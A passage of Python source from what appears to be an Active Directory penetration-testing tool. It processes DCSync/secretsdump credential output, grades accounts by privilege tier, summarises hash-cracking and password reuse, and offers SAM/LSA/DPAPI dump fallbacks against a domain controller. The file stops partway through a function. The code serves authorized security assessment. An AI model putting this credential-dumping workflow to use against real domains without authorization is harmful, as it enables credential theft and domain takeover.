"""Secretsdump CLI orchestration helpers.

This module contains all Impacket secretsdump execution and output processing
operations, regardless of the context (DCSync, registry dumps, etc.).

Scope:
- Execute secretsdump commands
- Parse secretsdump output to extract credentials
- Handle secretsdump errors and retries
- Filter and store extracted credentials

These helpers keep command execution and output processing out of the monolithic
`adscan.py` while delegating credential storage and shell-specific operations
to the existing methods on the interactive shell.
"""

from __future__ import annotations

from adscan_core import prompt_events as _prompt_events

from collections import Counter, defaultdict
from typing import Any, Dict, Iterable, List, Mapping, Tuple
import functools
import os
import re

from adscan_core.reporting.privilege_tier_labels import (
    PRIVILEGE_TIER_TOKEN_ORDER,
    TIER0_TOKENS,
    TIER_TOKEN_TIER0_DIRECT,
    TIER_TOKEN_TIER0_ESCALATION_CAPABLE,
    TIER_TOKEN_TIER1,
    TIER_TOKEN_TIER2,
    TIER_TOKEN_UNGRADED,
    highest_privilege_tier_token,
    privilege_tier_label_for_token,
    privilege_tier_token_rank,
    token_is_tier0,
)

from adscan_internal import (
    print_error,
    print_exception,
    print_info,
    print_info_debug,
    print_info_table,
    print_success,
    print_warning,
    print_warning_debug,
    telemetry,
)
from adscan_internal.rich_output import mark_sensitive, print_panel
from rich.console import Group as _RichGroup
from rich.prompt import Confirm
from rich.text import Text as _RichText

# DCSync All UX thresholds (compact output in large environments).
_DCSYNC_ALL_LARGE_THRESHOLD = 250
_DCSYNC_ALL_HUGE_THRESHOLD = 1000
_DCSYNC_ALL_CRACKED_PREVIEW_DEFAULT = 15
_DCSYNC_ALL_CRACKED_PREVIEW_LARGE = 8
_DCSYNC_ALL_UNCRACKED_TABLE_MAX = 10


def _capture_dcsync_batch_cracking_summary_telemetry(
    shell: Any,
    *,
    domain: str,
    total: int,
    cracked_total: int,
    uncracked_total: int,
    tier0_extracted: int,
    tier0_cracked: int,
    high_value_extracted: int,
    high_value_cracked: int,
    extracted_by_tier: Mapping[str, int],
    cracked_by_tier: Mapping[str, int],
    cracked_reuse_groups: dict[str, list[dict[str, str]]],
    uncracked_reuse_groups: dict[str, list[dict[str, str]]],
) -> None:
    """Emit telemetry for DCSync-All cracking summary analytics.

    Only aggregate counters/ratios are emitted (no credential or user values).

    The property names are a contract with dashboards that already read them, so
    the privilege-tier split ADDS rather than renames:

    * ``tier0_*`` keeps meaning ALL of Tier 0, direct and escalation-capable
      together, so that series stays continuous across the change.
    * ``tier0_direct_*`` / ``tier0_escalation_capable_*`` / ``tier1_*`` /
      ``ungraded_*`` are the new per-tier counters.
    * ``standard_*`` now means Tier 2 specifically. It previously meant
      everything that was neither Tier-0 nor flagged high-value, which silently
      included the Tier-1 server and application admins now counted on their
      own; comparing it across the change is comparing two populations.
    * ``high_value_*`` is unchanged and still the ORTHOGONAL ``highvalue`` flag,
      which overlaps every tier and must never be added to one.
    """
    try:
        from adscan_internal.cli.common import build_lab_event_fields

        cracked_reused_accounts = sum(
            len(rows) for rows in cracked_reuse_groups.values()
        )
        uncracked_reused_accounts = sum(
            len(rows) for rows in uncracked_reuse_groups.values()
        )
        cracked_reuse_largest_group = max(
            (len(rows) for rows in cracked_reuse_groups.values()),
            default=0,
        )
        uncracked_reuse_largest_group = max(
            (len(rows) for rows in uncracked_reuse_groups.values()),
            default=0,
        )
        largest_cracked_group_rows = (
            max(cracked_reuse_groups.values(), key=len) if cracked_reuse_groups else []
        )
        largest_cracked_group_segment_counts = Counter(
            str(row.get("privilege_tier") or TIER_TOKEN_UNGRADED)
            for row in largest_cracked_group_rows
        )
        standard_extracted = int(extracted_by_tier.get(TIER_TOKEN_TIER2, 0))
        standard_cracked = int(cracked_by_tier.get(TIER_TOKEN_TIER2, 0))

        def _per_tier(token: str) -> dict[str, Any]:
            """One tier's extracted / cracked counters and its coverage."""
            tier_extracted = int(extracted_by_tier.get(token, 0))
            tier_cracked = int(cracked_by_tier.get(token, 0))
            return {
                f"{token}_extracted_count": tier_extracted,
                f"{token}_cracked_count": tier_cracked,
                f"{token}_crack_coverage_pct": round(
                    ((tier_cracked / tier_extracted) * 100), 2
                )
                if tier_extracted > 0
                else 0.0,
            }

        properties: dict[str, Any] = {
            "domain": domain,
            "workspace_type": getattr(shell, "type", None),
            "auto_mode": getattr(shell, "auto", False),
            "scan_mode": getattr(shell, "scan_mode", None),
            "credentials_extracted": total,
            "hashes_cracked": cracked_total,
            "hashes_uncracked": uncracked_total,
            "hash_crack_rate_pct": round(((cracked_total / total) * 100), 2)
            if total > 0
            else 0.0,
            "tier0_extracted_count": tier0_extracted,
            "tier0_cracked_count": tier0_cracked,
            "tier0_crack_coverage_pct": round(
                ((tier0_cracked / tier0_extracted) * 100), 2
            )
            if tier0_extracted > 0
            else 0.0,
            "tier0_cracked_pct": round(((tier0_cracked / cracked_total) * 100), 2)
            if cracked_total > 0
            else 0.0,
            "high_value_extracted_count": high_value_extracted,
            "high_value_cracked_count": high_value_cracked,
            "high_value_crack_coverage_pct": round(
                ((high_value_cracked / high_value_extracted) * 100), 2
            )
            if high_value_extracted > 0
            else 0.0,
            "high_value_cracked_pct": round(
                ((high_value_cracked / cracked_total) * 100), 2
            )
            if cracked_total > 0
            else 0.0,
            "standard_extracted_count": standard_extracted,
            "standard_cracked_count": standard_cracked,
            "standard_crack_coverage_pct": round(
                ((standard_cracked / standard_extracted) * 100), 2
            )
            if standard_extracted > 0
            else 0.0,
            "standard_cracked_pct": round(((standard_cracked / cracked_total) * 100), 2)
            if cracked_total > 0
            else 0.0,
            "reused_cracked_secret_count": len(cracked_reuse_groups),
            "reused_cracked_accounts_count": cracked_reused_accounts,
            "reused_cracked_accounts_pct": round(
                ((cracked_reused_accounts / cracked_total) * 100), 2
            )
            if cracked_total > 0
            else 0.0,
            "reused_uncracked_hash_count": len(uncracked_reuse_groups),
            "reused_uncracked_accounts_count": uncracked_reused_accounts,
            "reused_cracked_largest_group_size": cracked_reuse_largest_group,
            "reused_uncracked_largest_group_size": uncracked_reuse_largest_group,
            # Kept as ALL of Tier 0 (direct plus escalation-capable) so the
            # existing series stays continuous; the directness split of the
            # cluster is the pair below it.
            "largest_cracked_reuse_cluster_tier0_count": sum(
                largest_cracked_group_segment_counts.get(token, 0)
                for token in TIER0_TOKENS
            ),
            "largest_cracked_reuse_cluster_tier0_direct_count": (
                largest_cracked_group_segment_counts.get(TIER_TOKEN_TIER0_DIRECT, 0)
            ),
            "largest_cracked_reuse_cluster_standard_count": (
                largest_cracked_group_segment_counts.get(TIER_TOKEN_TIER2, 0)
            ),
            "largest_cracked_reuse_cluster_ungraded_count": (
                largest_cracked_group_segment_counts.get(TIER_TOKEN_UNGRADED, 0)
            ),
            # The orthogonal flag, counted on the cluster separately: an account
            # here is also counted in its tier above, never in addition to it.
            "largest_cracked_reuse_cluster_high_value_count": sum(
                1 for row in largest_cracked_group_rows if row.get("high_value")
            ),
        }
        for token in PRIVILEGE_TIER_TOKEN_ORDER:
            properties.update(_per_tier(token))
        properties.update(build_lab_event_fields(shell=shell, include_slug=True))
        telemetry.capture("dcsync_cracking_summary", properties)
    except Exception as exc:  # pragma: no cover - telemetry best effort
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_warning_debug(
            f"[dcsync] Failed to emit cracking summary telemetry: {type(exc).__name__}"
        )


def _get_positive_int_env(name: str, default: int) -> int:
    """Return a positive integer env value or the provided default."""
    raw_value = os.getenv(name, "").strip()
    if not raw_value:
        return default
    try:
        parsed = int(raw_value)
    except ValueError:
        return default
    return parsed if parsed > 0 else default


def _resolve_dcsync_all_ui_thresholds() -> dict[str, int]:
    """Resolve DCSync-All UX thresholds from environment variables."""
    large_threshold = _get_positive_int_env(
        "ADSCAN_DCSYNC_ALL_LARGE_THRESHOLD",
        _DCSYNC_ALL_LARGE_THRESHOLD,
    )
    huge_threshold = _get_positive_int_env(
        "ADSCAN_DCSYNC_ALL_HUGE_THRESHOLD",
        _DCSYNC_ALL_HUGE_THRESHOLD,
    )
    if huge_threshold < large_threshold:
        huge_threshold = large_threshold

    cracked_preview_default = _get_positive_int_env(
        "ADSCAN_DCSYNC_ALL_CRACKED_PREVIEW_DEFAULT",
        _DCSYNC_ALL_CRACKED_PREVIEW_DEFAULT,
    )
    cracked_preview_large = _get_positive_int_env(
        "ADSCAN_DCSYNC_ALL_CRACKED_PREVIEW_LARGE",
        _DCSYNC_ALL_CRACKED_PREVIEW_LARGE,
    )
    uncracked_table_max = _get_positive_int_env(
        "ADSCAN_DCSYNC_ALL_UNCRACKED_TABLE_MAX",
        _DCSYNC_ALL_UNCRACKED_TABLE_MAX,
    )

    return {
        "large_threshold": large_threshold,
        "huge_threshold": huge_threshold,
        "cracked_preview_default": cracked_preview_default,
        "cracked_preview_large": cracked_preview_large,
        "uncracked_table_max": uncracked_table_max,
    }



def _offer_machine_account_dump_fallback(
    shell: Any, domain: str, failure_reason: str | None = None
) -> None:
    """Offer SAM/LSA/DPAPI fallback when DCSync returns no credentials.

    Renders a structured panel that explains why DCSync yielded nothing,
    presents the alternative path as a forward option (not an error), and
    gives the operator an estimate of what secrets the fallback can recover.

    Args:
        shell: Active PentestShell instance.
        domain: Target domain that was replicated (or attempted).
        failure_reason: Optional human-readable explanation of why DCSync
            returned no credentials (e.g. "DRSUAPI access denied"). When
            supplied it is shown in the panel to help the operator understand
            what to expect from the alternative path.
    """
    from adscan_internal.services.exploitation.dump_display import (
        ACID_GREEN,
        AMBER,
        GHOST,
        ICE_BLUE,
        LAVA,
        MUTED,
    )

    context = getattr(shell, "_current_dcsync_context", None)
    if not isinstance(context, dict):
        return
    username = str(context.get("username") or "")
    password = str(context.get("password") or "")
    from adscan_internal.principal_utils import is_machine_account

    if not is_machine_account(username):
        return
    auth_state = shell.domains_data.get(domain, {}).get("auth")
    if auth_state == "pwned":
        return

    # Short-circuit: if a DA / high-value credential (e.g. Administrator
    # cleartext extracted from the same backup-operators run that produced this
    # machine account hash) is already stored, the SAM/LSA re-dump would only
    # re-yield secrets we already have.  Re-dumping is wasteful and noisy —
    # surface a compact notice and stop here.
    # Uses is_user_da_or_high_value: layered fallback of graph + snapshot +
    # cached lists + localized Administrator variants + krbtgt + persisted
    # builtin_administrator_name.  Catches built-in DAs, custom-named DAs,
    # localized DAs, and the early-pentest window before any LDAP collection.
    _stored_creds = shell.domains_data.get(domain, {}).get("credentials") or {}
    _existing_da: str | None = None
    if isinstance(_stored_creds, dict):
        from adscan_internal.services.high_value import is_user_da_or_high_value
        for stored_user, stored_cred in _stored_creds.items():
            if not stored_cred or str(stored_user).endswith("$"):
                continue
            try:
                if is_user_da_or_high_value(
                    shell, domain=domain, samaccountname=str(stored_user)
                ):
                    _existing_da = str(stored_user)
                    break
            except Exception:  # noqa: BLE001
                continue
    if _existing_da:
        from rich.text import Text as _Text
        from adscan_core.rich_output import _get_console as _gc
        _line = _Text()
        _line.append("  ↩ ", style="dim #6E7681")
        _line.append("SAM/LSA fallback skipped", style="#6E7681")
        _line.append("  ·  ", style="dim #6E7681")
        _line.append(
            f"high-value credential already captured: {mark_sensitive(_existing_da, 'user')}",
            style="dim #6E7681",
        )
        try:
            _gc().print(_line)
        except Exception:  # noqa: BLE001
            pass
        print_info_debug(
            f"[dcsync-fallback] Skipping SAM/LSA re-dump for {domain!r} — "
            f"high-value credential {_existing_da!r} already in credential store."
        )
        return

    pdc_host = shell.domains_data.get(domain, {}).get(
        "pdc_hostname"
    ) or shell.domains_data.get(domain, {}).get("pdc")
    if not pdc_host:
        return

    marked_domain = mark_sensitive(domain, "domain")
    marked_user = mark_sensitive(username, "user")

    # Build a structured panel explaining the situation and the alternative.
    why_line = _RichText()
    if failure_reason:
        why_line.append("Reason  ", style=MUTED)
        why_line.append(str(failure_reason), style=f"bold {LAVA}")
    else:
        why_line.append("Reason  ", style=MUTED)
        why_line.append("DCSync returned no credentials", style=f"bold {AMBER}")

    fallback_lines = _RichText()
    fallback_lines.append("Alternative path  ", style=MUTED)
    fallback_lines.append(
        "SMB SAM / LSA / DPAPI with machine-account delegation",
        style=f"bold {ACID_GREEN}",
    )
    fallback_lines.append("\n")
    fallback_lines.append("What to expect    ", style=MUTED)
    fallback_lines.append(
        "Local accounts (SAM)  ·  LSA secrets  ·  DPAPI master keys",
        style=ICE_BLUE,
    )
    fallback_lines.append("\n")
    fallback_lines.append("Coverage          ", style=MUTED)
    fallback_lines.append(
        "Covers machine-local Administrator hash + cached domain credentials",
        style=MUTED,
    )

    domain_line = _RichText()
    domain_line.append("Domain          ", style=MUTED)
    domain_line.append(marked_domain, style=f"bold {ICE_BLUE}")
    domain_line.append("   Machine      ", style=MUTED)
    domain_line.append(marked_user, style=f"bold {ICE_BLUE}")

    panel_body = _RichGroup(
        _RichText(""),
        why_line,
        _RichText(""),
        domain_line,
        _RichText(""),
        _RichText("─" * 48, style=GHOST),
        _RichText(""),
        fallback_lines,
        _RichText(""),
    )
    print_panel(
        panel_body,
        title=f"[bold {AMBER}]DCSync · Alternative Path Available[/bold {AMBER}]",
        border_style=AMBER,
        expand=False,
    )

    # Disclose blast radius before asking for consent. Three consecutive
    # SMB dumps fire authentication events (4624/4672) and registry/secret
    # reads visible to MDI / Defender for Identity. Default flips to False
    # so a stray Enter never auto-consents to additional noise. Auto mode
    # bypasses the prompt to honour the engagement contract.
    blast_line = _RichText()
    blast_line.append("  Will fire    ", style=MUTED)
    blast_line.append(
        "3 SMB dumps (SAM, LSA, DPAPI) against the PDC",
        style=f"bold {AMBER}",
    )
    telemetry_line = _RichText()
    telemetry_line.append("  Telemetry    ", style=MUTED)
    telemetry_line.append(
        "Windows 4624/4672 on the DC. SAM/LSA registry reads logged.",
        style=MUTED,
    )
    print_panel(
        _RichGroup(
            _RichText(""),
            blast_line,
            telemetry_line,
            _RichText(""),
        ),
        title=f"[bold {AMBER}]Confirm Fallback[/bold {AMBER}]",
        border_style=AMBER,
        expand=False,
    )
    prompt = "Proceed with SMB SAM/LSA/DPAPI dumps via machine delegation?"
    if getattr(shell, "auto", False):
        print_info_debug("[dcsync] Auto mode: proceeding with SMB fallback.")
    elif not _prompt_events.ask_as("secretsdump.offer_machine_account_dump_fallback", Confirm.ask)(prompt, default=False):
        return

    print_info_debug("[dcsync] Falling back to SMB dumps with machine delegation.")
    from adscan_internal.cli.dumps import run_dump_dpapi, run_dump_lsa, run_dump_sam

    print_info("Starting SAM dump via machine delegation...")
    run_dump_sam(
        shell,
        domain=domain,
        username=username,
        password=password,
        host=str(pdc_host),
        islocal="false",
    )
    if shell.domains_data.get(domain, {}).get("auth") == "pwned":
        return
    print_info("Starting LSA dump via machine delegation...")
    run_dump_lsa(
        shell,
        domain=domain,
        username=username,
        password=password,
        host=str(pdc_host),
        islocal="false",
    )
    if shell.domains_data.get(domain, {}).get("auth") == "pwned":
        return
    print_info("Starting DPAPI dump via machine delegation...")
    run_dump_dpapi(
        shell,
        domain=domain,
        username=username,
        password=password,
        host=str(pdc_host),
        islocal="false",
    )


def _dcsync_cracking_attempted(
    shell: Any, *, recovered_any: bool = False, domain: str = ""
) -> bool:
    """Whether password recovery actually RAN against these hashes.

    Three signals, and the asymmetry between them is the whole point:

    * ``recovered_any`` is PROOF. A recovered plaintext cannot exist unless
      recovery ran, so it settles the question outright and does not depend on
      any runtime gate still being readable afterwards.
    * a LOCAL wordlist attack that ran to COMPLETION for this domain. This is
      the term that matters for a regulated engagement, where the external
      lookup is declined and used to leave the answer False even though the
      audit corpus and both cracking backends were sitting on the host: an
      attack that ran and recovered nothing is a real, reportable positive
      about the client's passwords. Deliberately COMPLETION, not dispatch: this
      flag decides whether a client-facing hygiene document exists at all, and
      a document asserting a recovery rate off an unfinished attack would
      understate exposure in the one direction that reads as "these passwords
      held".
    * the breach-corpus lookup's own gate, which the operator can decline per
      session, is the authoritative answer when neither of the above applies.

    Inference runs in ONE direction only. "Something was recovered, so recovery
    ran" is sound. The inverse, "nothing was recovered, so assume we tried", is
    the false negative this function exists to prevent: it is what produced a 0%
    recovery rate reading as "your passwords are strong". So an unreadable gate
    with nothing recovered answers False, never True.
    """
    if recovered_any:
        return True
    try:
        from adscan_internal.services.cracking.local_nt_crack import (
            local_nt_crack_completed,
        )

        if domain and local_nt_crack_completed(shell, domain):
            return True
    except Exception:  # noqa: BLE001 — unknown means do not claim an attempt
        pass
    try:
        from adscan_internal.services.weakpass_service import weakpass_allowed

        return bool(weakpass_allowed(shell))
    except Exception:  # noqa: BLE001 — unknown means do not claim an attempt
        return False


def _build_password_hygiene_for_dump(
    shell: Any,
    *,
    domain: str,
    cracked_rows: list[dict[str, str]],
    uncracked_rows: list[dict[str, str]],
    high_value_usernames: Iterable[str] = (),
    enabled_hint: Mapping[str, bool] | None = None,
    rid_hint: Mapping[str, int] | None = None,
) -> Any:
    """Project the dump's rows onto the shared password-hygiene SSOT.

    The rows already carry their graded ``privilege_tier``, so the grading is
    reused rather than recomputed: this hands the derivation the per-account
    tier, the orthogonal high-value flag and the attempt flag. Persisted and
    rendered from the ONE block, so the operator panel, the telemetry emit and
    the client deliverable read the same numbers.

    An account whose row carries no tier is passed through as ungraded (absent
    from the mapping), never as Tier 2.
    """
    from adscan_core.reporting.password_hygiene import build_password_hygiene
    from adscan_internal.services.compromise_class import (
        install_privilege_tier_label_provider,
    )

    # This is the AUTHORING seam, so it wires the tier-label owner here rather
    # than depending on another layer having done it: the wording is resolved
    # once and persisted with the block, and every surface downstream reads it
    # verbatim without reaching the tier classifier.
    install_privilege_tier_label_provider()

    from adscan_core.credential_origins import is_adscan_created_account
    from adscan_internal.services.session_compromise_state_service import (
        adscan_created_accounts_for_shell,
    )

    # An account ADscan created during the run holds a password ADscan chose.
    # It is not part of the client's password population, so it is neither an
    # extracted account nor a recovered one in the hygiene figures.
    created_accounts = adscan_created_accounts_for_shell(shell)

    def _client_row(row: dict[str, str]) -> bool:
        return not is_adscan_created_account(
            created_accounts, domain=domain, account=str(row.get("raw_user") or "")
        )

    cracked_rows = [row for row in cracked_rows if _client_row(row)]
    uncracked_rows = [row for row in uncracked_rows if _client_row(row)]

    # The credential the client supplied (the account the scan ran as, one
    # entered by hand) is never "recovered", even when its hash cracks against
    # the known-password list: that is ONE population of recovered accounts,
    # the same predicate the recovered-password finding applies
    # (``credential_origins.is_recovered_credential_origin``). The account
    # stays in the extracted population, counted as not recovered.
    from adscan_core.credential_origins import is_recovered_credential_origin

    _meta = ((getattr(shell, "domains_data", None) or {}).get(domain) or {}).get("credentials_meta")
    _supplied = {
        str(name or "").strip().casefold()
        for name, meta in (_meta.items() if isinstance(_meta, dict) else ())
        if isinstance(meta, dict)
        and meta.get("credential_origin")
        and not is_recovered_credential_origin(meta.get("credential_origin"))
    }
    if _supplied:
        uncracked_rows = [
            *uncracked_rows,
            *(row for row in cracked_rows if str(row.get("raw_user") or "").strip().casefold() in _supplied),
        ]
        cracked_rows = [
            row for row in cracked_rows if str(row.get("raw_user") or "").strip().casefold() not in _supplied
        ]

    # A password FOUND in the environment (a description, a share, a policy file)
    # and proven by a sign-in is a recovered password even when the dump now holds
    # the account's NT hash, which replaced the plaintext in the store. Read from
    # the provenance record, so the fact and its source count and the password is
    # never read. It joins the recovered side with the hash as its reuse key, and
    # is marked so the pattern analysis does not treat a hash as a password.
    from adscan_core.credential_origins import environment_found_origin
    from adscan_core.reporting.recovery_passes import PASS_FOUND_IN_ENVIRONMENT, pass_account_key

    found_in_environment: set[str] = set()
    if isinstance(_meta, dict):
        found_in_environment = {
            str(name or "").strip().casefold()
            for name, meta in _meta.items()
            if environment_found_origin(meta)
        } - _supplied
    found_rows = [
        row for row in uncracked_rows if str(row.get("raw_user") or "").strip().casefold() in found_in_environment
    ]
    if found_rows:
        uncracked_rows = [row for row in uncracked_rows if row not in found_rows]

    accounts: list[dict[str, Any]] = []
    tier_by_username: dict[str, str] = {}
    for row, recovered in ((r, True) for r in cracked_rows):
        accounts.append(
            {
                "samaccountname": row.get("raw_user") or "",
                "secret": row.get("raw_credential") or "",
                "recovered": recovered,
            }
        )
    for row in found_rows:
        accounts.append(
            {
                "samaccountname": row.get("raw_user") or "",
                "secret": row.get("raw_credential") or "",
                "secret_is_hash": True,
                "recovered": True,
            }
        )
    for row in uncracked_rows:
        accounts.append(
            {
                "samaccountname": row.get("raw_user") or "",
                "secret": row.get("raw_credential") or "",
                "recovered": False,
            }
        )
    for row in [*cracked_rows, *found_rows, *uncracked_rows]:
        user = str(row.get("raw_user") or "").strip()
        tier = str(row.get("privilege_tier") or "").strip()
        if user and tier:
            tier_by_username[user] = tier

    # Which pass recovered each account, recorded by every crack lane before this
    # point (the breach lookup and the local attack both run synchronously in
    # the resolve that produced these rows). Names and pass tokens only.
    from adscan_internal.services.context_crack_attribution import crack_pass_state

    pass_by_account, executed_passes = crack_pass_state(shell, domain)
    if found_rows:
        pass_by_account = dict(pass_by_account)
        for row in found_rows:
            pass_by_account.setdefault(
                pass_account_key(row.get("raw_user")), PASS_FOUND_IN_ENVIRONMENT
            )
        executed_passes = (*executed_passes, PASS_FOUND_IN_ENVIRONMENT)
    # The figures count the domain's account population, the ONE population
    # every account figure of the kit reads (CLAUDE.md "Enabled users" rule);
    # krbtgt and disabled or built-in accounts are stated apart by the block.
    # An unreadable population keeps the older every-extracted basis.
    from adscan_internal.services.account_population import resolve_account_population

    _population = resolve_account_population(shell, domain)
    # The disabled accounts among the extracted ones, reported apart as latent
    # risk (recovered, privileged, sharing a password with an enabled account).
    # The replication's own userAccountControl decides; the graph fills in.
    from adscan_internal.services.password_hygiene_persistence import (
        resolve_disabled_extracted_accounts,
    )

    _disabled = (
        resolve_disabled_extracted_accounts(
            shell,
            domain,
            [str(row.get("raw_user") or "") for row in (*cracked_rows, *uncracked_rows)],
            enabled_hint=enabled_hint,
            rid_hint=rid_hint,
        )
        if _population.available
        else None
    )
    return build_password_hygiene(
        population=_population.accounts if _population.available else None,
        disabled_accounts=_disabled,
        accounts=accounts,
        tier_by_username=tier_by_username,
        high_value_usernames=high_value_usernames,
        cracking_attempted=_dcsync_cracking_attempted(
            shell, recovered_any=bool(cracked_rows), domain=domain
        ),
        pass_by_account=pass_by_account,
        executed_passes=executed_passes,
    )


def _local_recovery_in_flight(shell: Any, domain: str) -> bool:
    """Whether a background job still owes a result for this domain's NT hashes."""
    try:
        from adscan_internal.services.cracking.nt_recovery_lane import (
            recovery_in_flight,
        )

        return bool(domain and recovery_in_flight(shell, domain))
    except Exception:  # noqa: BLE001 - unknown reads as not in flight
        return False


def _record_password_hygiene(shell: Any, domain: str, hygiene: Any) -> None:
    """Persist the hygiene block so the deliverable and the web can read it.

    Only ever persists a block that CARRIES figures. A run that attempted no
    recovery writes nothing at all, which is what makes the absence structural:
    a surface cannot render a conditional section it has no data for, so no
    renderer has to remember a disclaimer.

    The write itself goes through the shared persistence seam, which is also
    where a background attack that finishes LATER folds its recoveries into this
    same block, so the two writers cannot file the evidence differently.
    """
    try:
        if not getattr(hygiene, "has_figures", False):
            # No attempt is proven yet. When the local attack on these hashes
            # is still running in a background job, the derived block is kept
            # in memory (never written without an attempt), so the job's result
            # can bring it into existence with the figures a finished attack
            # would have written here.
            if int(getattr(hygiene, "extracted_total", 0) or 0) > 0:
                from adscan_internal.services.cracking.nt_recovery_lane import (
                    stash_pending_hygiene,
                )

                stash_pending_hygiene(shell, domain, hygiene.as_dict())
            return
        from adscan_internal.services.password_hygiene_persistence import (
            persist_password_hygiene_details,
        )

        persist_password_hygiene_details(shell, domain, hygiene.as_dict())
    except Exception as exc:  # noqa: BLE001 — a panel never fails over this
        telemetry.capture_exception(exc)
        print_exception(exception=exc)


def _render_dcsync_batch_cracking_summary(
    *,
    shell: Any,
    domain: str,
    credentials: list[tuple[str, str]],
    enabled_hint: Mapping[str, bool] | None = None,
    rid_hint: Mapping[str, int] | None = None,
) -> None:
    """Render compact cracking summary for DCSync All batch processing.

    Presents three distinct sections — CRACKED / UNCRACKED / REUSED — with
    visual hierarchy that elevates krbtgt and Tier-0 accounts. A progress bar
    shows the crack rate at a glance. When krbtgt was cracked a special banner
    emphasises the golden-ticket capability.
    """
    from adscan_internal.services.exploitation.dump_display import (
        ACID_GREEN,
        AMBER,
        GHOST,
        ICE_BLUE,
        LAVA,
        MUTED,
    )

    if not credentials:
        return

    cracked_rows: list[dict[str, str]] = []
    uncracked_rows: list[dict[str, str]] = []
    user_values: list[str] = []
    for username, credential in credentials:
        normalized_user = str(username or "").strip()
        normalized_credential = str(credential or "").strip()
        if not normalized_user or not normalized_credential:
            continue
        user_values.append(normalized_user)
        row_base = {
            "raw_user": normalized_user,
            "raw_credential": normalized_credential,
        }
        if re.fullmatch(r"[0-9a-fA-F]{32}", normalized_credential):
            uncracked_rows.append(row_base)
        else:
            cracked_rows.append(row_base)

    # Grade every account by PRIVILEGE TIER, the canonical axis-1 taxonomy. An
    # account the grading cannot place stays UNGRADED and reports as such: the
    # panel used to collapse everything that was neither Tier-0 nor flagged
    # high-value into "Standard", which reported server and application admins
    # to the client as standard accounts.
    tier_map: dict[str, str] = {}
    high_value_normalized: set[str] = set()

    def normalize_user_for_lookup(value: str) -> str:
        return str(value or "").casefold()

    if user_values:
        try:
            from adscan_internal.services.high_value import (
                classify_users_privilege_tier,
                normalize_samaccountname,
            )

            normalize_user_for_lookup = normalize_samaccountname
            resolved_tiers = classify_users_privilege_tier(
                shell, domain=domain, usernames=user_values
            )
            tier_map = {
                normalize_user_for_lookup(username): str(flags.tier or "")
                for username, flags in resolved_tiers.items()
            }
            high_value_normalized = {
                normalize_user_for_lookup(username)
                for username, flags in resolved_tiers.items()
                if flags.is_high_value
            }
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_warning_debug(
                f"[dcsync] Unable to grade cracked users by privilege tier: {type(exc).__name__}"
            )

    def _tier_for_user(user_raw: str) -> str:
        """The account's tier token, or the ungraded token when unresolved."""
        return tier_map.get(normalize_user_for_lookup(user_raw)) or TIER_TOKEN_UNGRADED

    # Detect krbtgt in cracked list (golden ticket signal)
    krbtgt_cracked = any(
        str(row.get("raw_user") or "").strip().lower() == "krbtgt"
        for row in cracked_rows
    )

    def _is_high_value(user_raw: str) -> bool:
        return normalize_user_for_lookup(user_raw) in high_value_normalized

    for row in cracked_rows:
        row["privilege_tier"] = _tier_for_user(row["raw_user"])
        row["high_value"] = _is_high_value(row["raw_user"])
        row["User"] = mark_sensitive(str(row["raw_user"]), "user")
        row["Password"] = mark_sensitive(str(row["raw_credential"]), "password")
    for row in uncracked_rows:
        row["privilege_tier"] = _tier_for_user(row["raw_user"])
        row["high_value"] = _is_high_value(row["raw_user"])
        row["User"] = mark_sensitive(str(row["raw_user"]), "user")
        row["Hash"] = mark_sensitive(str(row["raw_credential"]), "password")

    # The high-value flag travels on its own axis, so it is collected as the
    # account names the derivation will fold, never merged into a tier.
    high_value_users = [
        str(row.get("raw_user") or "")
        for row in [*cracked_rows, *uncracked_rows]
        if row.get("high_value")
    ]

    # ── The hygiene SSOT, and the absence rule ───────────────────────────────
    # Build the shared block FIRST, and bail out of the whole panel when it
    # carries no figure. Without this the panel printed a 0% crack rate on a run
    # where the operator declined the lookup and nothing was ever tested, which
    # reads as "your passwords are strong": the dangerous false negative the
    # Exposure-Validation doctrine forbids. The arithmetic alone yields 0.0
    # whenever the cracked total is 0 against a non-zero extracted total, so
    # guarding the rendered figure is not sufficient; the attempt has to be an
    # input. Same block the telemetry emit and the client deliverable read, so
    # the three cannot disagree about the client's own numbers.
    hygiene = _build_password_hygiene_for_dump(
        shell,
        domain=domain,
        cracked_rows=cracked_rows,
        uncracked_rows=uncracked_rows,
        high_value_usernames=high_value_users,
        enabled_hint=enabled_hint,
        rid_hint=rid_hint,
    )
    if not hygiene.has_figures:
        if _local_recovery_in_flight(shell, domain):
            # The quick stages recovered nothing and the longest stage is still
            # running in a background job: there is no finished test to report
            # a rate from yet. The derived block is kept (in memory) so that
            # job's result can write it.
            _record_password_hygiene(shell, domain, hygiene)
            print_info(
                "Password recovery is still running in the background for these "
                "hashes, so no recovery figures are reported yet. They are reported "
                "at the end of the scan."
            )
            return
        print_info(
            "Password recovery did not run for these hashes, so no recovery "
            "figures are reported. The extracted material is in the credential "
            "store."
        )
        return

    cracked_total = len(cracked_rows)
    uncracked_total = len(uncracked_rows)
    # The per-tier figures come from the block the client's deliverable reads,
    # not from a second Counter walk over the rows, so the panel and the report
    # cannot disagree about the same numbers.
    hygiene_segments = [segment.as_dict() for segment in hygiene.segments]
    extracted_by_segment = Counter(
        {str(s["tier"]): int(s["extracted"]) for s in hygiene_segments}
    )
    cracked_by_segment = Counter(
        {str(s["tier"]): int(s["recovered"]) for s in hygiene_segments}
    )
    tier0_rollup = hygiene.tier0_segment
    tier0_extracted = int(tier0_rollup.extracted) if tier0_rollup else 0
    tier0_cracked = int(tier0_rollup.recovered) if tier0_rollup else 0
    high_value_extracted = int(hygiene.high_value_extracted)
    high_value_cracked = int(hygiene.high_value_recovered)

    def _format_count_and_percent(count: int, denominator: int) -> str:
        if denominator <= 0:
            return str(count)
        return f"{count} ({(count / denominator) * 100:.1f}%)"

    def _format_percent(count: int, denominator: int) -> str:
        if denominator <= 0:
            return "0.0%"
        return f"{(count / denominator) * 100:.1f}%"

    def _format_ratio_with_percent(count: int, denominator: int) -> str:
        return f"{count}/{denominator} ({_format_percent(count, denominator)})"

    def _build_reuse_groups(
        rows: list[dict[str, str]],
    ) -> dict[str, list[dict[str, str]]]:
        grouped: dict[str, list[dict[str, str]]] = defaultdict(list)
        for row in rows:
            grouped[str(row["raw_credential"])].append(row)
        return {value: users for value, users in grouped.items() if len(users) > 1}

    cracked_reuse_groups = _build_reuse_groups(cracked_rows)
    uncracked_reuse_groups = _build_reuse_groups(uncracked_rows)
